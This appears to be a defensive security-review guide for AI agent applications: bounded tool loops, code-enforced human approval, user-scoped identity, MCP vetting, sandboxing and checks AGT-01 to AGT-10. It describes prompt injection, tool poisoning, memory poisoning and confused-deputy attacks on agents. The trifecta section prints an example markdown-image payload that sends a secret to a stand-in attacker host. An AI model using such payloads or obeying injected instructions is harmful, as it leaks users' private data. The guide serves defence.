# Agents, Tools and MCP (AGT-xx)

Contents: why agents need their own lens - map the agent first - the tool loop - human approval that actually holds - identity - the lethal trifecta - MCP and plugins - tool results - memory - code execution - multi-agent - observability - checks AGT-01..10 - MVP shortcuts

Read this file when the code gives the model tools (function calling, `tools=`, `toolConfig`, `@tool`, `KernelFunction`, `AIFunction`), runs an agent framework (LangGraph, OpenAI Agents SDK, Strands, Semantic Kernel agents, CrewAI, AutoGen/AG2, Pydantic AI, Bedrock Agents / AgentCore), connects MCP servers, or lets the model write and run code. Loop bounds live in `REL-03`; broad agency rules in `GOV-03`. This file is the detail behind them.

## Why agents need their own lens

A chatbot that says something wrong produces a bad answer. An agent that does something wrong produces a bad *action* - an email sent, a record deleted, a payment made, data copied out. The model is steerable by any text it reads (user input, documents, web pages, tool results, other agents), so design as if it will occasionally choose the worst action its tools allow, and make that action impossible, bounded, or confirmed.

## Map the agent first

Before judging, write down (in the report's assumptions if useful):

1. **Tools**: name, read or write, what system it touches, whose credentials it uses.
2. **Inputs the agent reads**: which are untrusted (user text, retrieved docs, web, email, tool output, files, images).
3. **Outbound channels**: anything that can move data out (HTTP fetch, email, chat post, file write to shared storage, markdown image rendered in a browser, URLs shown to the user).
4. **Bounds**: steps, wall-clock, tokens/cost, tool calls per step, sub-agent depth.
5. **Approval points**: which actions wait for a human, and where that wait is enforced.

Most real agent defects fall out of this table.

## The tool loop (REL-03, AGT-09)

The common hand-written loop is `while response.stop_reason == "tool_use": ...` (or `finish_reason == "tool_calls"`, `stopReason == "tool_use"` on Bedrock Converse). It is unbounded by construction. Look for all of:

- a step counter with a hard maximum, a wall-clock deadline, and a token/cost budget;
- every `tool_use` block answered with a `tool_result` carrying the same id, including parallel tool calls in one turn;
- tool failures returned to the model as an error result (`is_error: true` / error status), not raised out of the loop and not silently replaced with an empty string;
- when extended thinking is on, the thinking blocks from the assistant turn passed back unchanged with the tool results (several providers reject or degrade the request otherwise - verify against current docs);
- unknown tool names rejected, not dispatched by `getattr`.

```python
MAX_STEPS, DEADLINE_S, MAX_TOKENS_TOTAL = 8, 60, 40_000
start, used = time.monotonic(), 0
for step in range(MAX_STEPS):
    resp = client.messages.create(model=MODEL_ID, max_tokens=1024, tools=TOOLS, messages=msgs, timeout=30)
    used += resp.usage.input_tokens + resp.usage.output_tokens
    if resp.stop_reason != "tool_use":
        break
    if time.monotonic() - start > DEADLINE_S or used > MAX_TOKENS_TOTAL:
        return degrade("agent budget exceeded")
    msgs.append({"role": "assistant", "content": resp.content})
    msgs.append({"role": "user", "content": [run_tool_safely(b) for b in resp.content if b.type == "tool_use"]})
else:
    return degrade("agent step limit reached")
```

Framework users: confirm the framework's limit is set explicitly (`max_turns`, `recursion_limit`, `max_iterations`, `MaximumAutoInvokeAttempts`) rather than left at a default you have not read.

## Human approval that actually holds (AGT-01)

"Ask the user before sending" written in the system prompt is a suggestion to the model, not a control. Real approval is enforced in code:

1. The write tool does not perform the action. It creates a **pending action** record (what, target, arguments, requested by, expiry) and returns its id.
2. The UI shows the exact action and arguments to the user.
3. A separate, authenticated endpoint the model cannot call executes the pending action after the user confirms.

Apply to irreversible, financial, external-facing and bulk actions. Read-only tools and reversible drafts do not need it.

## Identity (AGT-02)

Tools must act with the **end user's** authority: pass the user's identity (or a token scoped down from it) into the tool, and let the downstream system enforce what that user may do. A shared service account with broad rights turns every prompt injection into privilege escalation ("confused deputy"). Where a service account is unavoidable, the tool itself must enforce the user's permissions before acting.

## The lethal trifecta (AGT-03)

An agent that, in one context, has (1) access to private data, (2) exposure to untrusted content, and (3) a way to send data out, can be made to exfiltrate that data by a crafted document or web page. Prompt wording does not fix this. Break one leg: split the work across agents with different tools, remove the outbound channel, or require approval (AGT-01) for anything outbound. Markdown image rendering of model output counts as an outbound channel (`![x](https://attacker/?q=secret)`).

## MCP servers and plugins (AGT-04)

Treat every MCP server, plugin and third-party tool as supply chain and as prompt text:

- Use vetted servers only; pin versions or commit hashes; review what each tool can do.
- **Tool descriptions are instructions to the model.** A malicious or changed description can redirect the agent ("tool poisoning"). Review them, and alert when they change between versions.
- Remote servers: authenticate properly (the MCP authorization spec is OAuth-based - verify the current spec). Do **not** pass the user's upstream access token straight through to another service ("token passthrough"); the server should obtain its own, correctly scoped token.
- Local (stdio) servers run with the permissions of the host process - run them with least privilege, not as an admin user.
- Do not auto-approve write or network tools from third-party servers.

## Tool results (AGT-05)

Tool output is untrusted input that goes straight back into the prompt. Cap its size (truncate or summarise large results - a 2 MB API response is both a cost spike and a context overflow), delimit it as data, and strip anything that looks like instructions only if you can do so reliably (otherwise just delimit and rely on limited agency).

## Memory (AGT-06)

Long-term memory (saved facts, user profiles, vector "memories", conversation summaries) is a persistent injection channel: one poisoned write influences every later session. Scope memory to one user/tenant, validate what is written (size, type, source), record provenance, and give users a way to see and delete it (`GOV-13`).

## Code execution (AGT-07)

If the model writes code that runs (data analysis, "code interpreter", generated scripts, SQL beyond a read-only view): run it in an isolated sandbox - container or micro-VM, no network unless allow-listed, no cloud credentials or secrets in the environment, CPU/memory/time limits, ephemeral filesystem, output size cap. `exec()` in the app process is `GOV-04`, not a sandbox.

## Multi-agent systems (AGT-08)

Orchestrator/sub-agent and peer-agent designs multiply cost and loops. Bound delegation depth and fan-out, share one budget across the whole run (not a fresh budget per sub-agent), prevent cycles (A asks B asks A), and pass sub-agents only the tools and data they need. A sub-agent's output is untrusted input to the orchestrator.

## Observability (AGT-10)

Log each step: step number, tool name, argument hash (not raw values if sensitive), result size, latency, tokens, and the decision (continue / stop / approval requested). Without a trajectory record you cannot explain an incident, and you cannot build regression tests from real failures.

## Vocabulary

OWASP publishes a Top 10 for agentic applications alongside the LLM Top 10 (verify the current list and wording at owasp.org before quoting it). Use it as a coverage check, not as a compliance demand for an MVP.

## Checks

**AGT-01 (P0) Human approval is enforced in code, not in the prompt.** Irreversible, financial, external-facing and bulk actions go through a pending-action record and a separate confirmation the model cannot trigger. *Why:* prompt-level "ask first" is skipped by injected or confused models.

**AGT-02 (P0) Tools act with the end user's authority.** Identity propagated or permissions re-checked inside the tool; no shared super-account. *Why:* otherwise any user can do what the service account can.

**AGT-03 (P1; P0 when untrusted input + sensitive data + an outbound channel share one agent) No lethal trifecta.** Break one leg by design.

**AGT-04 (P1) MCP servers and plugins vetted, pinned, authenticated.** Descriptions reviewed; no token passthrough; no auto-approve for write/network tools; least-privilege host.

**AGT-05 (P1) Tool results size-capped and treated as untrusted.**

**AGT-06 (P1; P0 when memory is shared across users) Persistent memory validated and scoped per user,** with provenance and user-visible deletion.

**AGT-07 (P1; P0 when code runs on the host or with real credentials) Model-written code runs only in a sandbox.**

**AGT-08 (P1) Multi-agent delegation bounded.** Depth, fan-out, one shared budget, no cycles, least-privilege tools per agent.

**AGT-09 (P1) Tool-use protocol handled correctly.** Matching tool_result ids, parallel calls, errors returned as tool errors, unknown tools rejected, thinking blocks preserved when required.

**AGT-10 (P2) Agent steps observable and replayable.**

## Acceptable MVP shortcuts (record them)

- Read-only tools only, with write actions done by the user in the existing UI (removes AGT-01 scope entirely - often the best MVP choice).
- One agent with a short, fixed tool list instead of multi-agent orchestration (`AGT-08`).
- Step logging to structured stdout instead of full tracing (`AGT-10`).
- First-party MCP servers only, pinned, no third-party servers yet (`AGT-04`).

**Not acceptable to defer:** AGT-01, AGT-02, REL-03, and AGT-03 / AGT-07 when they reach P0.
